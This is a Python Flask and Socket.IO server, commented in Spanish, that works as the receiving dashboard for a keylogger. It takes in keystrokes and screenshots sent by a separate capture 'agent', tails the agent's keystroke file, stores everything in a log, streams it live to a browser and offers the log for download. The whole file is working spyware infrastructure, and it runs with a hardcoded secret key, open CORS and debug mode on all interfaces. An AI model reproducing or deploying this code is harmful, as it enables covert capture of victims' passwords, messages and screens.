from flask import Flask, render_template, jsonify
from flask_socketio import SocketIO, emit
import json
import os
import datetime
import threading
import time
from collections import deque

app = Flask(__name__)
app.config['SECRET_KEY'] = 'tu-clave-secreta-aqui'
socketio = SocketIO(app, cors_allowed_origins="*")

# Usar deque para mejor manejo de límites
registros_teclado = deque(maxlen=100)
ultimas_capturas = deque(maxlen=20)

class DashboardLogger:
    def __init__(self, archivo_log="dashboard_teclado.log"):
        self.archivo_log = archivo_log
        # Crear directorio si no existe
        os.makedirs(os.path.dirname(archivo_log) if os.path.dirname(archivo_log) else '.', exist_ok=True)
        
        # Buffer para acumular texto antes de guardar
        self.buffer = ""
        self.ultimo_guardado = time.time()
        self.lineas_guardadas = 0
        
        # Crear archivo con cabecera si no existe
        if not os.path.exists(archivo_log):
            with open(archivo_log, 'w', encoding='utf-8') as f:
                f.write(f"=== DASHBOARD KEYLOG INICIADO {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n")
    
    def escribir_teclas(self, texto, timestamp):
        """Escribe texto en el archivo de log"""
        try:
            # Formatear timestamp
            ts_formateado = timestamp
            try:
                ts = datetime.datetime.fromisoformat(timestamp)
                ts_formateado = ts.strftime('%Y-%m-%d %H:%M:%S')
            except:
                pass
            
            # Escribir en el archivo
            with open(self.archivo_log, 'a', encoding='utf-8') as f:
                f.write(f"[{ts_formateado}] {texto}\n")
            
            self.lineas_guardadas += 1
            print(f"💾 Guardado en archivo local: {self.archivo_log}")
            
        except Exception as e:
            print(f"⚠️ Error guardando en archivo: {e}")
    
    def escribir_linea_completa(self, linea):
        """Escribe una línea completa en el archivo (para el monitor de archivos)"""
        try:
            with open(self.archivo_log, 'a', encoding='utf-8') as f:
                f.write(linea + '\n')
            self.lineas_guardadas += 1
        except Exception as e:
            print(f"⚠️ Error guardando línea: {e}")

# Crear instancia global del logger
dashboard_logger = DashboardLogger()

class MonitorArchivos:
    def __init__(self, archivo_log='../agente/registro_teclado.txt'):
        self.archivo_log = archivo_log
        self.ultima_posicion = 0
    
    def leer_nuevos_registros(self):
        """Lee solo las líneas nuevas del archivo de log del agente"""
        try:
            with open(self.archivo_log, 'r', encoding='utf-8') as f:
                f.seek(self.ultima_posicion)
                nuevas_lineas = f.readlines()
                self.ultima_posicion = f.tell()
                
                for linea in nuevas_lineas:
                    if linea.strip():
                        # Guardar en el archivo local del dashboard
                        dashboard_logger.escribir_linea_completa(linea.strip())
                        
                        # Agregar al deque para mostrar en web
                        registros_teclado.appendleft({
                            'texto': linea.strip(),
                            'timestamp': datetime.datetime.now().isoformat()
                        })
                
                return nuevas_lineas
        except FileNotFoundError:
            return []
    
    def monitorear_continuamente(self):
        """Monitorea el archivo en tiempo real"""
        while True:
            nuevas_lineas = self.leer_nuevos_registros()
            if nuevas_lineas:
                socketio.emit('nuevos_registros', {
                    'registros': list(registros_teclado),
                    'timestamp': datetime.datetime.now().isoformat()
                })
            time.sleep(1)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/api/registros')
def obtener_registros():
    return jsonify({
        'registros': list(registros_teclado),
        'total': len(registros_teclado)
    })

@app.route('/api/capturas')
def obtener_capturas():
    return jsonify({
        'capturas': list(ultimas_capturas),
        'total': len(ultimas_capturas)
    })

@socketio.on('connect')
def handle_connect():
    print('Cliente conectado al dashboard')
    emit('estado_inicial', {
        'registros': list(registros_teclado),
        'capturas': list(ultimas_capturas)
    })

@socketio.on('nueva_captura')
def handle_nueva_captura(data):
    """Recibe nueva captura desde el agente"""
    captura = {
        'timestamp': data.get('timestamp', datetime.datetime.now().isoformat()),
        'imagen': data.get('imagen', ''),
        'id': len(ultimas_capturas)
    }
    
    ultimas_capturas.appendleft(captura)
    
    socketio.emit('captura_recibida', {
        'capturas': list(ultimas_capturas)
    })

@socketio.on('nuevas_teclas')
def handle_nuevas_teclas(data):
    """Recibe múltiples teclas en un solo mensaje"""
    texto = data.get('texto', '')
    timestamp = data.get('timestamp', datetime.datetime.now().isoformat())
    cantidad = data.get('cantidad', 0)
    
    # Guardar en archivo local del dashboard
    dashboard_logger.escribir_teclas(texto, timestamp)
    
    # Formatear para mostrar en web
    texto_mostrar = texto.replace('\n', '↵ ').replace('\t', '→ ')
    
    entrada = {
        'texto': f"[{timestamp}] {texto_mostrar}",
        'timestamp': timestamp
    }
    
    registros_teclado.appendleft(entrada)
    
    socketio.emit('nuevos_registros', {
        'registros': list(registros_teclado),
        'timestamp': timestamp
    })

@socketio.on('nueva_tecla')
def handle_nueva_tecla(data):
    """Mantener compatibilidad con el formato anterior (por si acaso)"""
    tecla = data.get('tecla', '')
    timestamp = data.get('timestamp', datetime.datetime.now().isoformat())
    
    # Guardar en archivo local
    dashboard_logger.escribir_teclas(tecla, timestamp)
    
    # Formatear para mostrar
    tecla_mostrar = tecla
    if tecla == "\n":
        tecla_mostrar = "⏎"
    elif tecla == "[BACKSPACE]":
        tecla_mostrar = "⌫"
    elif tecla == "[DELETE]":
        tecla_mostrar = "⌦"
    elif tecla == "[ENTER]":
        tecla_mostrar = "⏎"
    elif tecla == "[SPACE]":
        tecla_mostrar = "␣"
    elif tecla == "[TAB]":
        tecla_mostrar = "⇥"
    
    entrada = {
        'texto': f"[{timestamp}] {tecla_mostrar}",
        'timestamp': timestamp,
        'tipo': 'tecla'
    }
    
    registros_teclado.appendleft(entrada)
    
    socketio.emit('nuevos_registros', {
        'registros': list(registros_teclado),
        'timestamp': timestamp
    })

@app.route('/api/descargar_log')
def descargar_log():
    """Endpoint para descargar el archivo de log"""
    try:
        with open(dashboard_logger.archivo_log, 'r', encoding='utf-8') as f:
            contenido = f.read()
        
        from flask import Response
        return Response(
            contenido,
            mimetype='text/plain',
            headers={'Content-Disposition': f'attachment;filename={os.path.basename(dashboard_logger.archivo_log)}'}
        )
    except Exception as e:
        return jsonify({'error': str(e)}), 404

def iniciar_monitoreo():
    monitor = MonitorArchivos()
    hilo = threading.Thread(target=monitor.monitorear_continuamente, daemon=True)
    hilo.start()

if __name__ == '__main__':
    print("="*50)
    print("📊 DASHBOARD DE MONITOREO")
    print("="*50)
    print(f"📝 Guardando registros en: {dashboard_logger.archivo_log}")
    print(f"🌐 Accede en: http://localhost:5000")
    print("="*50)
    
    iniciar_monitoreo()
    socketio.run(app, debug=True, host='0.0.0.0', port=5000)